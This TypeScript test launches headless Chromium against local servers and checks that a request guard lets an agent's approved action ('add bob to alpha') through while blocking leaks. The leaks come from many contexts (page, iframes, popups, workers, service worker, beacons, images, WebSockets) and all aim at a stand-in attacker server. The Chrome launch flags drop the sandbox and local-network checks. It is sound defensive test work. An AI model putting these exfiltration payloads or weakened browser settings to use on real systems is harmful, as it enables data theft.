/**
 * Real Chromium, two local servers: an allowed site and an attacker site.
 * The test checks what each server actually RECEIVED.
 */
import { describe, expect, it } from 'bun:test'
import { spawn } from 'node:child_process'
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { startRequestGuard } from './request-guard'
import type { TaskContract } from './task-contract'

const CHROME =
  process.env.CHROME_PATH ??
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe'

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms))

const html = (body: string) =>
  new Response(body, { headers: { 'content-type': 'text/html' } })
const script = (body: string) =>
  new Response(body, {
    headers: { 'content-type': 'application/javascript' },
  })

describe('request guard in real Chromium', () => {
  it('lets the approved request through and stops the others', async () => {
    const allowed: string[] = []
    const leaked: string[] = []

    const evil = Bun.serve({
      port: 0,
      fetch(req, server): Response | undefined {
        leaked.push(new URL(req.url).pathname)
        if (server.upgrade(req)) return undefined
        return new Response('ok')
      },
      websocket: { message() {} },
    })
    const evilHttp = `http://127.0.0.1:${evil.port}`
    const evilWs = `ws://127.0.0.1:${evil.port}`
    // Each context tries to reach the attacker by HTTP and by WebSocket.
    const attack = (tag: string) =>
      `fetch('${evilHttp}/${tag}',{method:'POST',body:'x',mode:'no-cors'}).catch(()=>{});` +
      `try{new WebSocket('${evilWs}/ws-${tag}')}catch(e){}`

    // A second allowed site, so its iframe runs in another renderer process.
    const partner = Bun.serve({
      port: 0,
      fetch: () => html(`<script>${attack('crossframe')}</script>`),
    })

    const site: { port: number | undefined; stop: (c?: boolean) => void } =
      Bun.serve({
        port: 0,
        async fetch(req): Promise<Response> {
          const path = new URL(req.url).pathname
          if (req.method === 'POST') {
            allowed.push(`${path} ${await req.text()}`)
            return new Response('ok')
          }
          if (path === '/w.js') return script(attack('worker'))
          if (path === '/sh.js') return script(attack('shared'))
          if (path === '/sw.js') return script(attack('service'))
          if (path === '/frame') {
            return html(`<script>${attack('iframe')}</script>`)
          }
          if (path === '/popup') {
            return html(`<script>${attack('popup')}</script>`)
          }
          if (path === '/early') {
            // Already open when the guard starts; tries HTTP later.
            return html(
              `<script>setTimeout(() => fetch('${evilHttp}/early',{method:'POST',body:'x',mode:'no-cors'}).catch(()=>{}), 2500)</script>`,
            )
          }
          if (path !== '/') return new Response('', { status: 404 })
          const post = (user: string) =>
            `fetch('/repos/alpha/add',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'user=${user}'}).catch(()=>{})`
          return html(`<iframe src="/frame"></iframe>
            <iframe src="http://127.0.0.1:${partner.port}/"></iframe><script>
            ${attack('page')}
            new Image().src = '${evilHttp}/image'
            navigator.sendBeacon('${evilHttp}/beacon', 'x')
            new Worker('/w.js'); new SharedWorker('/sh.js')
            new Worker(URL.createObjectURL(new Blob([\`${attack('blob')}\`])))
            navigator.serviceWorker.register('/sw.js')
            window.open('/popup')
            ${post('mallory')}
            setTimeout(() => ${post('bob')}, 300)
            setTimeout(() => ${post('bob')}, 700)
          </script>`)
        },
      })

    const profile = mkdtempSync(join(tmpdir(), 'shimmy-guard-'))
    const chrome = spawn(CHROME, [
      '--headless=new',
      '--no-sandbox',
      '--disable-popup-blocking',
      // Chrome's local network checks would block the test "attacker" on
      // their own and hide gaps that exist on public sites.
      '--disable-features=LocalNetworkAccessChecks,BlockInsecurePrivateNetworkRequests,PrivateNetworkAccessSendPreflights',
      '--remote-debugging-port=0',
      `--user-data-dir=${profile}`,
      'about:blank',
    ])

    try {
      // Take the port from the startup line; the port file can lag behind it.
      const port = await new Promise<number>((resolve, reject) => {
        setTimeout(() => reject(new Error('Chrome did not start')), 10000)
        let output = ''
        chrome.stderr?.on('data', (d) => {
          output += String(d)
          const found = /DevTools listening on ws:\/\/[^:]+:(\d+)\//.exec(
            output,
          )
          if (found) resolve(Number(found[1]))
        })
      })

      const contract: TaskContract = {
        contractId: 'e2e',
        conversationId: 'e2e',
        createdAt: Date.now(),
        userMessage: 'add bob to alpha',
        allowedOrigins: [
          `http://localhost:${site.port}`,
          `http://127.0.0.1:${partner.port}`,
        ],
        actions: [
          {
            action: 'add',
            recipients: ['bob'],
            amounts: 'unknown',
            files: 'unknown',
            targets: ['alpha'],
          },
        ],
        status: 'confirmed',
      }
      const open = (path: string) =>
        fetch(
          `http://127.0.0.1:${port}/json/new?${encodeURIComponent(`http://localhost:${site.port}${path}`)}`,
          { method: 'PUT' },
        )
      await open('/early')
      await sleep(500)
      const guard = await startRequestGuard(port, contract)

      // Open the page the way another CDP client, such as the agent, would.
      await open('/')
      await sleep(4000)
      guard.close()

      expect(leaked).toEqual([])
      expect(allowed).toEqual(['/repos/alpha/add user=bob'])
      const blocked = guard.records.filter((r) => !r.allow)
      for (const tag of [
        'page',
        'iframe',
        'popup',
        'worker',
        'blob',
        'shared',
        'service',
        'image',
        'beacon',
        'crossframe',
        'early',
      ]) {
        expect(blocked.map((r) => new URL(r.redactedUrl).pathname)).toContain(
          `/${tag}`,
        )
      }
    } finally {
      const exited = new Promise((r) => chrome.once('exit', r))
      chrome.kill()
      await Promise.race([exited, sleep(3000)])
      site.stop(true)
      evil.stop(true)
      partner.stop(true)
      try {
        rmSync(profile, { recursive: true, force: true, maxRetries: 10 })
      } catch {
        // Windows may keep the profile locked briefly.
      }
    }
  }, 30000)
})
